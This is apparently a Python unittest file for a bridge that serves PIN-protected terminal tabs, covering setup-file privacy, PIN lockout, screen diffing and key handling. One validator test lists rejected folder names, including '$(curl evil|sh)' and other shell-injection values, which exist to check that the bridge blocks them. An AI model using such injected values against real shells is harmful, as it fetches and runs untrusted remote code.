"""Terminal tabs: the setup file and PIN checks, the screen as row lines, keys,
and a terminal tab over the v2 link (a command in a pty, its screen in pyte).
Runs bridge.py --demo over pipes; bridges in one test share a state folder.
Run with:
    python3 -m unittest discover -s tests
Needs pyte (pip install pyte).
"""
import json
import os
import shutil
import stat
import subprocess
import sys
import tempfile
import time
import unittest

sys.path.insert(0, os.path.dirname(__file__))
sys.path.insert(0, os.path.join(os.path.dirname(__file__), ".."))
from v2client import Client, BRIDGE  # noqa: E402
import bridge  # noqa: E402

PIN = "s3cret-pin"

needs_pyte = unittest.skipIf(bridge.pyte is None, "pyte is not installed")


def rows_of(lines, sid=3):
    """{row: text} from the %R lines among `lines` (later lines win)."""
    out = {}
    for l in lines:
        if l.startswith(f"{sid}%R "):
            parts = l.split(" ", 3)
            out[int(parts[1])] = parts[3] if len(parts) > 3 else ""
    return out


def alive(pid):
    try:
        with open(f"/proc/{pid}/stat") as f:
            return f.read().rsplit(")", 1)[1].split()[0] != "Z"
    except FileNotFoundError:
        pass
    except OSError:
        return False
    out = subprocess.run(["ps", "-o", "stat=", "-p", str(pid)],
                         capture_output=True, text=True).stdout.strip()
    return bool(out) and not out.startswith("Z")


def hexkeys(text):
    return text.encode("mac_roman").hex()


def read_json(path):
    with open(path) as f:
        return json.load(f)


def write_json(path, obj):
    with open(path, "w") as f:
        json.dump(obj, f)


def read_text(path):
    with open(path) as f:
        return f.read()


class SetupFileTest(unittest.TestCase):
    def setUp(self):
        self.state = tempfile.mkdtemp(prefix="se30state")
        self.addCleanup(shutil.rmtree, self.state, True)

    def test_folder_names_that_could_reach_the_shell_get_no_terminal(self):
        for ok in ("claude30", "my project", "a.b-c_d+e@f,g=h"):
            self.assertTrue(bridge.terminal_project_ok(ok), ok)
        for bad in ("$(curl evil|sh)", "`id`", "a\"b", "a'b", "-rf", " lead", "x;y", "a$b"):
            self.assertFalse(bridge.terminal_project_ok(bad), bad)

    def test_pin_rules_match_the_mac_dialog(self):
        # The Mac's PIN dialog takes 16 characters at most and no spaces.
        self.assertIsNone(bridge.pin_problem("s" * 16))
        self.assertIsNotNone(bridge.pin_problem("s" * 17))
        self.assertIsNotNone(bridge.pin_problem("short"))
        self.assertIsNotNone(bridge.pin_problem("two words"))
        self.assertIsNotNone(bridge.pin_problem("caf\u00e9-pin"))

    def test_setup_file_is_private_and_holds_no_pin(self):
        bridge.write_terminal_config(self.state, "tmux new -A -s x-{project}", PIN)
        path = bridge.terminal_path(self.state)
        self.assertEqual(stat.S_IMODE(os.stat(path).st_mode), 0o600)
        self.assertNotIn(PIN, read_text(path))
        cfg, why = bridge.load_terminal_config(self.state)
        self.assertIsNone(why)
        self.assertEqual(cfg["command"], "tmux new -A -s x-{project}")
        self.assertEqual(cfg["failures"], 0)

    def run_setup(self, *lines):
        return subprocess.run([sys.executable, BRIDGE, "--state-dir", self.state, "--terminal-setup"],
                              input="\n".join(lines) + "\n", capture_output=True, text=True,
                              timeout=60)

    def test_setup_command_writes_the_file(self):
        r = self.run_setup("sh -c 'echo {project}'", "", PIN, PIN)
        self.assertEqual(r.returncode, 0, r.stderr)
        cfg, why = bridge.load_terminal_config(self.state)
        self.assertIsNone(why)
        self.assertEqual(cfg["command"], "sh -c 'echo {project}'")
        self.assertEqual(cfg["term"], "xterm-256color")
        self.assertNotIn(PIN, r.stdout + r.stderr)

    def test_setup_refuses_a_short_pin_and_a_mismatch(self):
        r = self.run_setup("", "", "12345", "12345")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("PIN must be", r.stderr)
        r = self.run_setup("", "", PIN, PIN + "x")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("differ", r.stderr)
        self.assertFalse(os.path.exists(bridge.terminal_path(self.state)))

    def test_loader_says_why_a_file_is_unusable(self):
        self.assertEqual(bridge.load_terminal_config(self.state), (None, None))
        path = bridge.terminal_path(self.state)
        with open(path, "w") as f:
            f.write("{not json")
        os.chmod(path, 0o600)
        cfg, why = bridge.load_terminal_config(self.state)
        self.assertIsNone(cfg)
        self.assertIn("not a usable setup file", why)
        bridge.write_terminal_config(self.state, "sh", PIN)
        os.chmod(path, 0o644)
        cfg, why = bridge.load_terminal_config(self.state)
        self.assertIsNone(cfg)
        self.assertIn("can be read by other users", why)


class PinGateTest(unittest.TestCase):
    def setUp(self):
        self.state = tempfile.mkdtemp(prefix="se30state")
        self.addCleanup(shutil.rmtree, self.state, True)
        bridge.write_terminal_config(self.state, "sh", PIN)

    def gate(self):
        cfg, _ = bridge.load_terminal_config(self.state)
        return bridge.PinGate(bridge.terminal_path(self.state), cfg)

    def set_failures(self, n):
        path = bridge.terminal_path(self.state)
        cfg = read_json(path)
        cfg["failures"] = n
        write_json(path, cfg)

    def test_new_setup_during_a_call_is_not_overwritten(self):
        g = self.gate()                                   # a call is live
        bridge.write_terminal_config(self.state, "sh", "new-pin-99")   # owner rotates the PIN
        self.assertEqual(g.check(PIN)[0], "ok")           # still the old copy in memory
        g2 = self.gate()
        g.check("wrong-pin")                              # the old call saves its count
        cfg = read_json(bridge.terminal_path(self.state))
        self.assertEqual(cfg["salt"], g2.cfg["salt"])     # the new setup is still there
        self.assertEqual(g.check("new-pin-99"), ("ok", 0))
        self.assertEqual(g.check(PIN)[0], "bad")

    def test_an_unsaved_count_locks_the_call(self):
        g = self.gate()
        os.remove(bridge.terminal_path(self.state))       # the state folder went away
        self.assertEqual(g.check("wrong-pin"), ("locked", 0))
        self.assertEqual(g.check(PIN), ("locked", 0))

    def test_good_pin_resets_the_stored_count(self):
        self.set_failures(4)
        g = self.gate()
        self.assertEqual(g.check(PIN), ("ok", 0))
        self.assertTrue(g.ok)
        self.assertEqual(self.gate().cfg["failures"], 0)

    def test_three_wrong_pins_refuse_the_rest_of_the_call_only(self):
        g = self.gate()
        self.assertEqual(g.check("nope-nope"), ("bad", 2))
        self.assertEqual(g.check("nope-nope"), ("bad", 1))
        self.assertEqual(g.check("nope-nope"), ("bad", 0))
        self.assertEqual(g.check(PIN), ("bad", 0))      # right PIN, but the call is refused
        self.assertFalse(g.ok)
        self.assertEqual(self.gate().check(PIN), ("ok", 0))   # the next call may try again

    def test_ten_wrong_pins_over_calls_lock_until_setup_is_rerun(self):
        for _ in range(3):
            g = self.gate()
            for _ in range(3):
                g.check("nope-nope")
        g = self.gate()
        self.assertEqual(g.check("nope-nope"), ("locked", 0))      # the tenth
        for _ in range(2):
            self.assertEqual(self.gate().check(PIN), ("locked", 0))   # even the right one
        bridge.write_terminal_config(self.state, "sh", PIN)
        self.assertEqual(self.gate().check(PIN), ("ok", 0))


@needs_pyte
class ScreenTest(unittest.TestCase):
    def feed(self, cols, rows, data):
        s = bridge.TermScreen(cols, rows)
        st = bridge.pyte.ByteStream(s)
        st.feed(data if isinstance(data, bytes) else data.encode())
        return s, st

    def frame(self, screen, sent=None, sent_cursor=None, bell=False):
        now = bridge.term_snapshot(screen)
        cur = (min(screen.cursor.y, screen.lines - 1), min(screen.cursor.x, screen.columns - 1),
               0 if screen.cursor.hidden else 1)
        return now, cur, [l.decode("mac_roman") for l in
                          bridge.term_frame(3, now, sent, cur, sent_cursor, bell)]

    def test_first_frame_sends_the_size_every_row_and_the_cursor(self):
        s, _ = self.feed(10, 3, "hi")
        _, _, lines = self.frame(s)
        self.assertEqual(lines, ["3%S 10 3", "3%R 0 - hi", "3%R 1 -", "3%R 2 -", "3%C 0 2 1"])

    def test_one_changed_character_sends_one_row_and_the_cursor(self):
        s, st = self.feed(10, 3, "hi")
        now, cur, _ = self.frame(s)
        st.feed(b"\r\nyo")
        _, _, lines = self.frame(s, now, cur)
        self.assertEqual(lines, ["3%R 1 - yo", "3%C 1 2 1"])

    def test_nothing_changed_sends_nothing(self):
        s, _ = self.feed(10, 3, "hi")
        now, cur, _ = self.frame(s)
        self.assertEqual(self.frame(s, now, cur)[2], [])

    def test_a_scroll_costs_one_scroll_line_and_the_new_row(self):
        s, st = self.feed(10, 3, "aaa\r\nbbb\r\nccc")
        now, cur, _ = self.frame(s)
        st.feed(b"\r\nddd")                     # the screen scrolls up one row
        _, _, lines = self.frame(s, now, cur)
        self.assertEqual(lines, ["3%U 0 2 1", "3%R 2 - ddd", "3%C 2 3 1"])

    def test_a_fixed_status_row_stays_out_of_the_scroll_region(self):
        s, st = self.feed(10, 5, "\x1b[1;4r1\r\n2\r\n3\r\n\x1b[5;1H\x1b[7mstatus\x1b[0m\x1b[3;1H")
        now, cur, _ = self.frame(s)
        st.feed(b"\x1b[4;1H\n4")
        _, _, lines = self.frame(s, now, cur)
        self.assertEqual(lines[0], "3%U 0 3 1")
        self.assertEqual(len([l for l in lines if "%R" in l]), 1)

    def test_reverse_or_background_highlights_but_not_both(self):
        s, _ = self.feed(12, 1, "a\x1b[7mb\x1b[0mc\x1b[41md\x1b[0m\x1b[7;41me\x1b[0m")
        rows = bridge.term_snapshot(s)
        self.assertEqual(rows[0][1], ((1, 1), (3, 3)))

    def test_every_row_has_one_byte_per_cell(self):
        s, _ = self.feed(12, 1, "a中b\U0001F600cé─")
        text, _ = bridge.term_snapshot(s)[0]
        self.assertEqual(len(text), 12)
        self.assertEqual(text[:1], b"a")
        self.assertIn(b"?", text)
        self.assertIn(b"-", text)               # the box-drawing line
        self.assertIn(bytes([0x8E]), text)      # e acute in Mac Roman

    def test_a_long_span_list_is_merged_to_fit_the_payload(self):
        s, _ = self.feed(132, 1, "".join("\x1b[7mx\x1b[0m " for _ in range(60)))
        row = bridge.term_snapshot(s)[0]
        self.assertGreater(len(row[1]), 40)
        line = bridge.term_row_line(3, 0, row)
        self.assertLessEqual(len(line) - len(b"3%R "), bridge.TERM_PAYLOAD_MAX)
        spans = line.split(b" ", 3)[2].decode()
        covered = {x for a, b in (p.split("-") for p in spans.split(",")) for x in range(int(a), int(b) + 1)}
        for a, b in row[1]:
            self.assertTrue(set(range(a, b + 1)) <= covered)

    def test_bell_is_sent_once_before_the_cursor(self):
        s, _ = self.feed(10, 2, "x\a\a")
        _, _, lines = self.frame(s, bell=s.belled)
        self.assertEqual(lines.count("3%G"), 1)
        self.assertLess(lines.index("3%G"), lines.index(next(l for l in lines if "%C" in l)))

    def test_the_alternate_screen_gives_back_the_normal_one(self):
        s, st = self.feed(10, 3, "shell")
        st.feed(b"\x1b[?1049h\x1b[2Jvim")
        self.assertEqual(s.display[0].rstrip(), "vim")
        st.feed(b"\x1b[?1049l")
        self.assertEqual(s.display[0].rstrip(), "shell")

    def test_the_132_column_switch_is_ignored(self):
        s, st = self.feed(80, 3, "x\x1b[?3h")
        self.assertEqual(s.columns, 80)

    def test_the_program_gets_its_cursor_position_report(self):
        s = bridge.TermScreen(10, 3)
        got = []
        s.out = got.append
        bridge.pyte.ByteStream(s).feed(b"ab\x1b[6n")
        self.assertEqual(got, [b"\x1b[1;3R"])


class KeysTest(unittest.TestCase):
    def test_special_keys_follow_the_programs_cursor_key_mode(self):
        self.assertEqual(bridge.term_keys("~A"), b"\x1b[A")
        self.assertEqual(bridge.term_keys("~A", True), b"\x1bOA")
        self.assertEqual(bridge.term_keys("~H~E~P~N~X"), b"\x1b[H\x1b[F\x1b[5~\x1b[6~\x1b[3~")

    def test_control_and_mac_roman_bytes(self):
        self.assertEqual(bridge.term_keys("0161"), b"\x01a")
        self.assertEqual(bridge.term_keys("8e"), b"\xc3\xa9")      # e acute

    def test_malformed_input_is_dropped(self):
        self.assertEqual(bridge.term_keys("61zz62"), b"a")
        self.assertEqual(bridge.term_keys("6~"), b"")
        self.assertEqual(bridge.term_keys("~?61"), b"a")
        self.assertEqual(bridge.term_keys("+1"), b"")


@needs_pyte
class TabTest(unittest.TestCase):
    def setUp(self):
        self.root = tempfile.mkdtemp()
        for name in ("alpha", "beta", "*"):
            os.mkdir(os.path.join(self.root, name))
        self.state = tempfile.mkdtemp(prefix="se30state")
        self.work = tempfile.mkdtemp(prefix="se30work")
        for d in (self.root, self.state, self.work):
            self.addCleanup(shutil.rmtree, d, True)

    def setup_terminal(self, command="echo ready; exec cat", term="xterm-256color"):
        bridge.write_terminal_config(self.state, command, PIN, term)

    def client(self, *args, env=None):
        e = {"SE30_EVICT_WAIT": "3"}
        e.update(env or {})
        c = Client("--demo", "--projects", self.root, *args, state_dir=self.state, env=e)
        self.addCleanup(c.reap)
        c.hello()
        return c

    def pin(self, c, pin=PIN):
        start = len(c.lines)
        c.send(f"!PIN {pin}")
        i = c.wait_for(lambda l: l.startswith("#PIN "), start=start)
        return c.text()[i]

    def open_term(self, c, sid=3, name="alpha", size="40 10"):
        start = len(c.lines)
        c.send(f"{sid}%O {size} {name}")
        i = c.wait_for(lambda l: l.startswith(f"{sid}O ") or l.startswith(f"{sid}X "), start=start)
        return c.text()[i], start

    def screen_has(self, c, text, start=0, timeout=10, sid=3):
        c.wait_for(lambda l: l.startswith(f"{sid}%R ") and text in l, timeout, start)

    def test_not_offered_without_a_setup_file(self):
        c = self.client()
        ok = [l for l in c.text() if l.startswith("#OK")][0]
        self.assertNotIn("term", ok.split())
        start = len(c.lines)
        c.send("3%O 40 10 alpha")
        c.wait_line("3X not available", start=start)
        c.close()

    def test_not_offered_when_the_file_is_unusable(self):
        self.setup_terminal()
        os.chmod(bridge.terminal_path(self.state), 0o644)
        c = self.client()
        self.assertNotIn("term", [l for l in c.text() if l.startswith("#OK")][0].split())
        self.assertIn("can be read by other users", c.stderr_now().decode())
        c.close()

    def test_pin_then_open_draws_the_screen(self):
        self.setup_terminal()
        c = self.client()
        self.assertTrue([l for l in c.text() if l.startswith("#OK")][0].endswith(" term"))
        first, _ = self.open_term(c)
        self.assertEqual(first, "3X pin needed")
        self.assertEqual(self.pin(c), "#PIN ok")
        first, start = self.open_term(c)
        self.assertEqual(first, "3O alpha")
        self.screen_has(c, "ready", start)
        i = c.wait_for(lambda l: l.startswith("3%S "), start=start)
        self.assertEqual(c.text()[i], "3%S 40 10")
        c.wait_for(lambda l: l.startswith("3%C "), start=start)
        self.assertEqual(rows_of(c.text()[start:])[0], "ready")
        c.close()

    def test_the_command_runs_in_the_project_folder(self):
        self.setup_terminal("pwd; exec cat")
        c = self.client()
        self.pin(c)
        _, start = self.open_term(c, name="beta")
        self.screen_has(c, os.path.join(os.path.realpath(self.root), "beta"), start)
        c.close()

    def test_typing_reaches_the_program_and_its_echo_comes_back(self):
        self.setup_terminal()
        c = self.client()
        self.pin(c)
        _, start = self.open_term(c)
        self.screen_has(c, "ready", start)
        mark = len(c.lines)
        c.send("3%K " + hexkeys("hi") + "0d")
        self.screen_has(c, "hi", mark)
        c.close()

    def test_wrong_pins_count_down_then_refuse_the_call_but_not_claude_tabs(self):
        self.setup_terminal()
        c = self.client()
        self.assertEqual(self.pin(c, "wrong-pin"), "#PIN bad 2")
        self.assertEqual(self.pin(c, "wrong-pin"), "#PIN bad 1")
        self.assertEqual(self.pin(c, "wrong-pin"), "#PIN bad 0")
        self.assertEqual(self.pin(c), "#PIN bad 0")
        self.assertEqual(self.open_term(c)[0], "3X pin needed")
        self.assertEqual(c.open(1, "alpha"), "1O alpha")
        c.wait_line("1>")
        c.close()

    def test_a_locked_setup_says_locked(self):
        self.setup_terminal()
        path = bridge.terminal_path(self.state)
        cfg = read_json(path)
        cfg["failures"] = bridge.PIN_LOCK_AT
        write_json(path, cfg)
        c = self.client()
        self.assertEqual(self.pin(c), "#PIN locked")
        self.assertEqual(self.open_term(c)[0], "3X pin needed")
        c.close()

    def test_only_listed_projects_open(self):
        self.setup_terminal()
        c = self.client()
        self.pin(c)
        for name in ("nope", "*", "../alpha", "alpha/.."):
            self.assertEqual(self.open_term(c, name=name)[0], "3X not available", name)
        c.close()

    def test_terminals_share_the_tab_limit_and_numbers(self):
        self.setup_terminal()
        c = self.client("--max-sessions", "2")
        self.pin(c)
        self.assertEqual(c.open(1, "alpha"), "1O alpha")
        self.assertEqual(self.open_term(c, 2)[0], "2O alpha")
        self.assertEqual(self.open_term(c, 3)[0], "3X too many tabs")
        self.assertEqual(self.open_term(c, 2)[0], "2X already open")
        c.close()

    def test_claude_only_lines_sent_to_a_terminal_do_nothing(self):
        self.setup_terminal()
        c = self.client()
        self.pin(c)
        _, start = self.open_term(c)
        self.screen_has(c, "ready", start)
        for line in ("3M opus -", "3V off", "3V on", "3@ plan", "3!STOP", "3L .", "3P hello",
                     "3A 1 y", "3Y 0123456789abcdef alpha", "3%Z what"):
            c.send(line)
        self.assertEqual(c.open(1, "alpha"), "1O alpha")
        c.wait_line("1>")
        mark = len(c.lines)
        c.send("3%K " + hexkeys("ok") + "0d")
        self.screen_has(c, "ok", mark)
        c.close()

    def test_closing_a_terminal_ends_every_process_it_started(self):
        pids = os.path.join(self.work, "pids")
        self.setup_terminal(f"echo $$ > {pids}; sleep 1000 & echo $! >> {pids}; wait")
        c = self.client()
        self.pin(c)
        _, start = self.open_term(c)
        deadline = time.monotonic() + 10
        while time.monotonic() < deadline and not (os.path.exists(pids) and len(read_text(pids).split()) == 2):
            time.sleep(0.05)
        shell, sleeper = (int(p) for p in read_text(pids).split())
        self.assertTrue(alive(sleeper))
        c.send("3X")
        c.wait_line("3X closed", start=start)
        deadline = time.monotonic() + 5
        while time.monotonic() < deadline and (alive(shell) or alive(sleeper)):
            time.sleep(0.05)
        self.assertFalse(alive(sleeper))
        self.assertFalse(alive(shell))
        c.close()

    def test_quitting_the_call_ends_the_terminal(self):
        pids = os.path.join(self.work, "pids")
        self.setup_terminal(f"echo $$ > {pids}; exec sleep 1000")
        c = self.client()
        self.pin(c)
        self.open_term(c)
        deadline = time.monotonic() + 10
        while time.monotonic() < deadline and not (os.path.exists(pids) and read_text(pids).strip()):
            time.sleep(0.05)
        pid = int(read_text(pids))
        c.send("!QUIT")
        c.close()
        deadline = time.monotonic() + 5
        while time.monotonic() < deadline and alive(pid):
            time.sleep(0.05)
        self.assertFalse(alive(pid))

    def test_a_program_that_ends_shows_its_last_screen_and_frees_the_number(self):
        self.setup_terminal("echo bye")
        c = self.client()
        self.pin(c)
        _, start = self.open_term(c)
        end = c.wait_line("3X ended", start=start)
        self.screen_has(c, "bye", start)
        self.assertLess(c.text().index(next(l for l in c.text()[start:] if "bye" in l)), end)
        self.assertEqual(self.open_term(c)[0], "3O alpha")
        c.close()

    def test_the_program_sees_the_size_and_a_resize_reaches_it(self):
        self.setup_terminal("trap 'echo winched; stty size' WINCH; stty size; while :; do sleep 0.05; done")
        c = self.client()
        self.pin(c)
        _, start = self.open_term(c, size="50 12")
        self.screen_has(c, "12 50", start)
        mark = len(c.lines)
        c.send("3%S 40 10")
        c.wait_line("3%S 40 10", start=mark)
        self.screen_has(c, "winched", mark)
        self.screen_has(c, "10 40", mark)
        c.close()

    def test_ctrl_c_interrupts_the_foreground_program(self):
        self.setup_terminal("PS1='go> ' exec sh")
        c = self.client()
        self.pin(c)
        _, start = self.open_term(c)
        self.screen_has(c, "go>", start)
        c.send("3%K " + hexkeys("sleep 100") + "0d")
        time.sleep(0.5)
        mark = len(c.lines)
        c.send("3%K 03" + hexkeys("echo alive") + "0d")
        self.screen_has(c, "alive", mark, timeout=5)
        c.close()

    def test_the_program_does_not_inherit_tmux_or_colorterm(self):
        self.setup_terminal('echo "T=[$TMUX][$COLORTERM][$TERM][$SE30_EVICT_WAIT]"; exec cat')
        c = self.client(env={"TMUX": "/tmp/x,1,0", "COLORTERM": "truecolor"})
        self.pin(c)
        _, start = self.open_term(c)
        self.screen_has(c, "T=[][][xterm-256color][]", start)
        c.close()

    def test_a_flood_of_output_ends_as_one_screen_not_thousands_of_rows(self):
        self.setup_terminal("seq 1 10000; exec cat")
        c = self.client()
        self.pin(c)
        _, start = self.open_term(c)
        self.screen_has(c, "10000", start, timeout=30)
        time.sleep(0.5)
        rows = [l for l in c.text()[start:] if l.startswith("3%R ")]
        self.assertLess(len(rows), 1500)
        self.assertEqual(max(int(v) for v in rows_of(c.text()[start:]).values() if v.isdigit()), 10000)
        c.close()

    def test_a_hidden_terminal_sends_nothing_and_redraws_when_shown(self):
        self.setup_terminal()
        c = self.client()
        self.pin(c)
        _, start = self.open_term(c)
        self.screen_has(c, "ready", start)
        c.send("3%F 0")
        time.sleep(0.2)
        mark = len(c.lines)
        c.send("3%K " + hexkeys("zz") + "0d")
        time.sleep(0.6)
        self.assertEqual([l for l in c.text()[mark:] if l.startswith("3%")], [])
        c.send("3%F 1")
        c.wait_for(lambda l: l.startswith("3%S "), start=mark)
        self.screen_has(c, "zz", mark)
        c.close()

    def test_vim_style_alternate_screen_comes_and_goes(self):
        self.setup_terminal("printf 'shell\\n'; sleep 0.3; printf '\\033[?1049h\\033[2Jeditor'; sleep 0.6; "
                            "printf '\\033[?1049l'; exec cat")
        c = self.client()
        self.pin(c)
        _, start = self.open_term(c)
        self.screen_has(c, "editor", start)
        mark = len(c.lines)
        self.screen_has(c, "shell", mark)
        c.close()


if __name__ == "__main__":
    unittest.main()
